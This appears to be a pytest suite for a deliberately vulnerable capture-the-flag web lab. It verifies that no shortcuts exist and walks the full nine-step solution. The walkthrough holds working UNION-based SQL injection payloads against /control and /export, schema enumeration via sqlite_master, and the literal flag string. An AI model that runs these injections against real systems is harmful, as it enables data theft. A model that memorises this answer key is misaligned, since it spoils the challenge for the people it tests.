"""Test Phase 5: LLM-Resistance, Anti-Shortcut Verification, and Investigation Multi-Step Validation.
Confirms no shortcuts exist, false leads exist, and the 9-step chain functions as required.
"""
import base64
import os
import re
import pytest


class TestShortcutsAndLeakage:
    """Verify that no shortcuts exist and no leaks are present."""

    def test_nonexistent_flag_endpoints(self, client, auth):
        """Verify /flag, /admin, /debug, /api/flag do not exist (404)."""
        auth.login()
        endpoints = ['/flag', '/admin', '/debug', '/api/flag', '/api/v1/flag', '/flag.txt', '/secret']
        for ep in endpoints:
            resp = client.get(ep)
            assert resp.status_code == 404, f"Endpoint {ep} should return 404, got {resp.status_code}"

    def test_no_flag_in_templates_or_static(self):
        """Verify the flag does not appear in HTML, CSS, JS, README, or .env files."""
        root_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        targets = ['app/templates', 'app/static', 'README.md', '.env.example']
        pattern = re.compile(r'(?:flag|owasp)\{[a-z0-9_]{4,}\}', re.IGNORECASE)

        for target in targets:
            full_path = os.path.join(root_dir, target)
            if os.path.isfile(full_path):
                with open(full_path, 'r', encoding='utf-8', errors='ignore') as f:
                    content = f.read()
                assert not pattern.search(content), f"Found flag pattern in {target}"
            elif os.path.isdir(full_path):
                for dirpath, _, filenames in os.walk(full_path):
                    for fname in filenames:
                        fpath = os.path.join(dirpath, fname)
                        with open(fpath, 'r', encoding='utf-8', errors='ignore') as f:
                            content = f.read()
                        assert not pattern.search(content), f"Found flag pattern in {fpath}"

    def test_no_flag_in_database_error_messages(self, client, auth):
        """Verify that deliberate SQL errors do not disclose the flag."""
        auth.login()
        # Search syntax error
        resp1 = client.get("/control?q='")
        assert b"sqlite3.OperationalError" in resp1.data
        assert b"flag{" not in resp1.data.lower()
        assert b"owasp{" not in resp1.data.lower()

        # Export syntax error
        resp2 = client.get("/export?reference='")
        assert b"sqlite3.OperationalError" in resp2.data
        assert b"flag{" not in resp2.data.lower()
        assert b"owasp{" not in resp2.data.lower()


class TestFalseLeadsAndInvestigationChain:
    """Verify presence of realistic false leads and validation of the 9-step chain."""

    def test_system_events_false_leads(self, client, auth):
        """Verify system_events table has realistic leads that do not directly reveal the flag."""
        auth.login()
        # Normal authenticated view
        resp = client.get('/system-events')
        assert resp.status_code == 200
        assert b"SYS-PWR-04" in resp.data
        assert b"TKT-8841-SEC" in resp.data
        assert b"TAPE-POOL-B" in resp.data
        assert b"flag{" not in resp.data.lower()
        assert b"owasp{" not in resp.data.lower()

    def test_exports_false_leads(self, client, auth):
        """Verify other export manifests return routine telemetry and audit data, not the flag."""
        auth.login()
        for ref in ['ARC-1001', 'ARC-1002', 'ARC-8A22', 'ARC-91BD']:
            resp = client.get(f'/export?reference={ref}')
            assert resp.status_code == 200
            assert ref.encode() in resp.data
            assert b"flag{" not in resp.data.lower()
            assert b"owasp{" not in resp.data.lower()

    def test_full_logical_progression(self, client, auth):
        """Validate all 9 steps of the investigation from blind start to flag recovery."""
        # Step 1: Login
        login_resp = auth.login()
        assert login_resp.status_code == 200

        # Step 2: Test SQLi on /control (LIKE context, 3 columns)
        sqli_test = client.get("/control?q=' UNION SELECT 1, 2, 3 --")
        assert sqli_test.status_code == 200
        assert b">1<" in sqli_test.data or b"2" in sqli_test.data

        # Step 3: Enumerate tables from sqlite_master
        schema_query = "/control?q=' UNION SELECT 1, sql, tbl_name FROM sqlite_master WHERE type='table' --"
        schema_resp = client.get(schema_query)
        assert schema_resp.status_code == 200
        for table in [b"records", b"incident_notes", b"exports", b"archive", b"system_events"]:
            assert table in schema_resp.data

        # Step 4: Discover suppressed record REC-0909 in records table
        rec_query = "/control?q=' UNION SELECT id, title, status FROM records WHERE status!='ACTIVE' --"
        rec_resp = client.get(rec_query)
        assert rec_resp.status_code == 200
        assert b"REC-0909" in rec_resp.data

        # Step 5: Discover incident notes for REC-0909 referencing ARC-7F19
        notes_query = "/control?q=' UNION SELECT author, content, record_id FROM incident_notes WHERE record_id='REC-0909' --"
        notes_resp = client.get(notes_query)
        assert notes_resp.status_code == 200
        assert b"ARC-7F19" in notes_resp.data

        # Step 6: Query /export with ARC-7F19 (or via second SQLi with quoted equality)
        export_resp = client.get('/export?reference=ARC-7F19')
        assert export_resp.status_code == 200
        assert b"ARC-7F19" in export_resp.data
        assert b"flag{" not in export_resp.data.lower()
        assert b"owasp{" not in export_resp.data.lower()

        # Step 7: Second SQLi verification on /export (4 columns)
        export_sqli = client.get("/export?reference=' UNION SELECT 1, 'INJ_REF', 'W0lOSkVDVEVEXQ==', '2026-01-01' --")
        assert export_sqli.status_code == 200
        assert b"INJ_REF" in export_sqli.data

        # Step 8: Extract Base64 payload container
        match = re.search(r'<textarea id="payload-box"[^>]*>([A-Za-z0-9+/=\s]+)</textarea>', export_resp.data.decode('utf-8'))
        assert match is not None
        b64_payload = match.group(1).strip().replace('\n', '').replace(' ', '')

        # Step 9: Decode payload to obtain flag
        decoded = base64.b64decode(b64_payload).decode('utf-8', errors='ignore')
        flag_match = re.search(r'(?:flag|owasp)\{[a-z0-9_]+\}', decoded, re.IGNORECASE)
        assert flag_match is not None
        assert "sqli_4rch1v3_1nv3st1g4t0r_0909_7f19" in flag_match.group(0)
